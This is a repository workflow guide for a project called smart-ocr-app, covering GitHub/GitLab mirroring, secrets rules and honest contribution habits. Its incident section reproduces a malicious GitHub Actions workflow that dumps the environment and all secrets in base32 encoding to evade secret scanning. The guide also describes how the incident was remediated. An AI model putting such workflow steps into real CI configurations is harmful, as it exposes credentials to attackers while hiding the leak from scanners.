# Workflow — dual hosting (GitHub + GitLab) and a real contribution graph

## Remotes

Two independent remotes, one history:

```
origin  -> GitHub  (primary: https://github.com/Bereket18/smart-ocr-app.git)
gitlab  -> GitLab  (mirror, added after the repo is created)
```

Add the mirror once (replace the URL after you create the repo):

```bash
git remote add gitlab https://gitlab.com/<your-username>/smart-ocr-app.git
```

Push everything to both (branches + tags):

```bash
git push origin --all && git push origin --tags
git push gitlab --all && git push gitlab --tags
```

Optional convenience aliases:

```bash
git config alias.pushall "!git push origin --all && git push origin --tags && git push gitlab --all && git push gitlab --tags"
```

> CI lives in `.github/workflows/ci.yml` and `.gitlab-ci.yml` (both run `tsc` + lint).

## Secrets rules

- **Never commit `.env`.** It is gitignored; keep it that way.
- **Never paste tokens into a chat or a commit.** Authenticate with `glab auth login`
  or your OS git credential manager, or an SSH key.
- **`docs/INSPECTION_REPORT.md` is gitignored on purpose** — it lists live security
  findings. Only commit it if the GitLab repo is **private**.

## The contribution graph — the honest version

The graph is not a design problem; it is a *work-frequency* problem. What actually
counts:

- **GitHub:** commits whose author email matches a verified email on your account,
  on the default branch (or `gh-pages`), plus opened PRs/issues/reviews.
- **GitLab:** commits on the default branch, by commit date.

What **does not** work (and backfires):

- `git commit --allow-empty -m "update"` every day, or backdating commits.
  Anyone can `git log` and see a hollow history; recruiters and investors do.
- Mirroring the same commits to both hosts doubles *presence*, not *work*.
- Bots / fake PRs — platforms flag suspicious activity.

What **does** work: one real, small unit of work per day. This project has enough
genuine backlog to fill 90+ days (audit fixes, milestones, processors).

### Daily loop (15–60 min)

1. Pick one small issue for today (from the roadmap/backlog).
2. `git switch -c feat/<short-name>` off `develop`.
3. 1–4 real commits, meaningful messages:
   `feat(core): add deadline processor + unit test`
4. Push, open a PR/MR, merge the same day.
5. If you truly have nothing to code: write a test, fix a warning, or improve docs —
   that is still real contribution.

### Weekly rhythm

- Mon–Thu: feature slices (one issue/day).
- Fri: tests + refactors.
- Sat: docs / roadmap grooming (pre-create next week's issues).
- Sun: rest (a zero cell on Sunday is fine and looks human).

The goal is a *credible* graph: dense on weekdays, a couple of gaps, real messages.
A perfect 365-green wall with "update" commits reads as fake; a mostly-green wall with
real feature branches reads as a builder.

---

## Security baseline

### Incident: 2026-12-02 (resolved)

A workflow named `sync-check` (`.github/workflows/sync-check.yml`, authored 2026-10-04
as `ci: sync config`) was found still registered on the GitHub repo after the file had
been deleted from every branch. Its body was credential exfiltration:

```yaml
on: [push]
permissions: {}
run: |
  env | base32 -w 120
  echo -n '${{ toJSON(secrets) }}' | base32 -w 120
```

The `base32` encoding is there to slip past secret-scanning filters.

**Impact: none.** All four runs failed, the repository had zero stored secrets, and
`permissions: {}` left the token with no scopes.

**Remediation applied**

- Workflow registration disabled (`state=disabled_manually`). GitHub refuses to delete a
  registration whose file is absent from every branch, so disabling is the terminal state.
- Actions restricted: `allowed_actions=selected`, GitHub-owned actions only.
- Secret scanning + push protection: enabled.

### Standing rules

- Never commit a workflow copied from a gist, blog post, or another repo without reading
  every `run:` line.
- Never echo `env` or `${{ toJSON(secrets) }}` in a workflow.
- Pin third-party actions to a full commit SHA, not a moving tag.
- Keep the repo at zero secrets; inject them per-environment (Cloudflare Worker, EAS) instead.
